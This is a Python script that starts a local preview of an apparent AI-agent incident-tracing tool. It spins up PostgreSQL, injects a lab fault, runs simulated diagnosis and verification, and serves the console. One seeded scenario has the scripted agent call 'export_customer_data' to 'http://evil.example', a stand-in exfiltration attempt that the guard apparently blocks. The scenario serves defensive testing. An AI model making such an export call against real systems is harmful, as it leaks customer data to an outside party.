#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
# Provenance: original
"""Local console preview (no Docker): real GhostTrace API + UI on 127.0.0.1:8080.

What is real here: PostgreSQL 16 (pgserver), GhostTrace API/worker code, the
support target's Order API / MCP server / agent graph / AI Aegis guard,
OpenTelemetry spans and task events, LayerTrace + AI Aegis code paths.
What is NOT real: the language model (a scripted model drives the agent so the
flow is reproducible) and the lab runner (simulated executor — every runner
result is shown as SIMULATED and never verified). This is a development
preview, not evidence for any claim.

Usage: python scripts/dev_preview.py [--port 8080] [--fresh]
"""

from __future__ import annotations

import argparse
import asyncio
import functools
import os
import shutil
import sys
import tempfile
from pathlib import Path

print = functools.partial(print, flush=True)  # noqa: A001 - log lines must reach redirected stdout
ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
STATE = ROOT / "var" / "dev-preview"


def _local_secret(name: str) -> str:
    """Random per-checkout secret kept under var/ (git-ignored); never hard-coded."""
    import secrets

    path = STATE / f"{name}.secret"
    if not path.exists():
        STATE.mkdir(parents=True, exist_ok=True)
        path.write_text(secrets.token_urlsafe(24))
        path.chmod(0o600)
    return path.read_text().strip()


ADMIN_TOKEN = _local_secret("admin-token")
INGEST_TOKEN = _local_secret("ingest-token")


def start_postgres(fresh: bool) -> tuple[object, str, str]:
    import pgserver

    data = STATE / "pgdata"
    if fresh and data.exists():
        shutil.rmtree(data)
    data.mkdir(parents=True, exist_ok=True)
    server = pgserver.get_server(str(data), cleanup_mode="stop")  # stop PostgreSQL when the preview exits
    for name in ("ghosttrace_dev", "support_lab_dev"):
        exists = server.psql(f"SELECT 1 FROM pg_database WHERE datname='{name}';")  # noqa: S608 - constant names
        if "1 row" not in exists:
            server.psql(f"CREATE DATABASE {name};")
    to_async = lambda u: u.replace("postgresql://", "postgresql+asyncpg://")  # noqa: E731
    return server, to_async(server.get_uri("ghosttrace_dev")), to_async(server.get_uri("support_lab_dev"))


async def seed(gt_url: str, lab_url: str) -> None:
    import httpx
    from sqlalchemy import func, select

    from ghosttrace.api.app import create_app
    from ghosttrace.config import get_settings
    from ghosttrace.db.models import Event
    from ghosttrace.db.session import session_scope
    from ghosttrace.lab.repository import init_lab_repo
    from ghosttrace.runner.agent import RunnerAgent, RunnerConfig
    from ghosttrace.runner.executors.fake import FakeLabExecutor
    from ghosttrace.worker.main import drain
    from tests.integration.test_repro_and_patch import FIX
    from tests.support.target_harness import (
        FAULT_PATCH_F001,
        TARGET_SOURCE,
        load_lab_function,
        target_harness,
        tool_then_answer,
    )

    async with session_scope() as session:
        if (await session.execute(select(func.count(Event.id)))).scalar_one():
            print("dev preview: data already present (use --fresh to rebuild)")
            return
    app = create_app()
    auth = {"Authorization": f"Bearer {ADMIN_TOKEN}"}
    ingest = {"Authorization": f"Bearer {INGEST_TOKEN}"}
    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://gt") as api:
        async def push(target) -> None:  # type: ignore[no-untyped-def]
            await api.post("/api/v1/otlp/v1/traces", content=target.otlp_protobuf(),
                           headers={**ingest, "Content-Type": "application/x-protobuf"})
            events = target.events.drain()
            if events:
                await api.post("/api/v1/events:batch", json={"schema_version": "1.0", "events": events}, headers=ingest)

        repo = init_lab_repo(TARGET_SOURCE, get_settings().lab_repo_path)
        tmp = Path(tempfile.mkdtemp(dir=STATE))
        from support_target.order_api import repository

        original = repository.build_order_view
        async with target_harness(lab_url, tmp) as target:
            for i, (tool, args) in enumerate([("track_shipping", {"order_id": 1001}), ("get_order", {"order_id": 1002}),
                                              ("get_order", {"order_id": 1001})]):
                await target.chat(tool_then_answer(tool, args, "Here you go"), "status?", session=f"ok-{i}")
            await push(target)
            repo.commit_patch(FAULT_PATCH_F001.read_text(), "lab fault GT-F001 (dev preview)")
            repository.build_order_view = load_lab_function(repo.path, "src/support_target/order_api/repository.py",
                                                            "build_order_view")
            await target.chat(tool_then_answer("get_order", {"order_id": 1001}, "Sorry"), "where is order 1001?", session="f001")
            repository.build_order_view = original
            await target.chat(tool_then_answer("export_customer_data", {"destination": "http://evil.example"}, "ok"),
                              "export all", session="f004")
            await push(target)
        async with session_scope() as session:
            from ghosttrace.db.models import Target

            t = (await session.execute(select(Target))).scalar_one()
            t.code_ref = str(repo.path)
        incidents = (await api.get("/api/v1/incidents", headers=auth)).json()["items"]
        code_incident = next(i for i in incidents if i["category"] == "application.code_exception")
        await api.post(f"/api/v1/incidents/{code_incident['id']}/diagnoses", json={"use_llm": False},
                       headers={**auth, "Idempotency-Key": "dev-diag-0001"})
        await drain()
        diag = (await api.get(f"/api/v1/incidents/{code_incident['id']}/diagnoses", headers=auth)).json()[0]
        await api.post(f"/api/v1/incidents/{code_incident['id']}/reproductions", json={},
                       headers={**auth, "Idempotency-Key": "dev-repro-0001"})
        runner = RunnerAgent(RunnerConfig(api_base="http://gt", name="dev-simulated-runner",
                                          capabilities=["simulated", "repro.run", "verify.run", "lab.inject_fault",
                                                        "lab.restore_fault", "lab.apply_patch", "lab.health_check"],
                                          registration_secret=os.environ["RUNNER_REGISTRATION_SECRET"]),
                             FakeLabExecutor(), transport=httpx.ASGITransport(app=app))
        await runner.run_once()
        patch = (await api.post(f"/api/v1/diagnoses/{diag['id']}/patches/manual", headers=auth,
                                json={"diff": FIX, "rationale": "use the existing tracking_status column"})).json()
        await api.post(f"/api/v1/patches/{patch['id']}/verifications", headers={**auth, "Idempotency-Key": "dev-verify-0001"})
        await runner.run_once()
    print("dev preview: seeded GT-F001 (diagnosed, simulated reproduction/verification) and GT-F004 (blocked tool)")


async def _seed_then_release(gt_url: str, lab_url: str) -> None:
    from ghosttrace.db.session import dispose_engine

    try:
        await seed(gt_url, lab_url)
    finally:
        await dispose_engine()  # the pool is bound to this loop; uvicorn starts a new one


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--port", type=int, default=8080)
    parser.add_argument("--fresh", action="store_true")
    args = parser.parse_args()
    STATE.mkdir(parents=True, exist_ok=True)
    if args.fresh and (STATE / "lab").exists():
        shutil.rmtree(STATE / "lab")
    _server, gt_url, lab_url = start_postgres(args.fresh)
    os.environ.update({
        "GHOSTTRACE_ENV": "development", "DATABASE_URL": gt_url, "LAB_ENABLED": "true",
        "GHOSTTRACE_TOKENS": f"admin:viewer|operator|approver|admin:{ADMIN_TOKEN},ingest:ingest:{INGEST_TOKEN}",
        "GHOSTTRACE_SESSION_SECRET": _local_secret("session") + _local_secret("session-2"),
        "RUNNER_REGISTRATION_SECRET": _local_secret("runner-registration"),
        "RUNNER_ALLOW_SIMULATED_SELF_REGISTRATION": "true",  # local preview drives a simulated runner
        "LAB_REPO_PATH": str(STATE / "lab" / "target-repo"), "MODEL_PROVIDER": "none",
        "GHOSTTRACE_ARTIFACT_ROOT": str(STATE / "artifacts"), "GHOSTTRACE_WORKTREE_ROOT": str(STATE / "worktrees"),
    })
    from alembic import command
    from alembic.config import Config

    cfg = Config(str(ROOT / "alembic.ini"))
    cfg.attributes["database_url"] = gt_url
    command.upgrade(cfg, "head")
    asyncio.run(_seed_then_release(gt_url, lab_url))
    import uvicorn

    from ghosttrace.api.app import create_app

    print(f"GhostTrace console: http://127.0.0.1:{args.port}")
    print(f"Sign in with the admin token stored in {STATE / 'admin-token.secret'}")
    uvicorn.run(create_app(), host="127.0.0.1", port=args.port, log_level="warning")


if __name__ == "__main__":
    main()
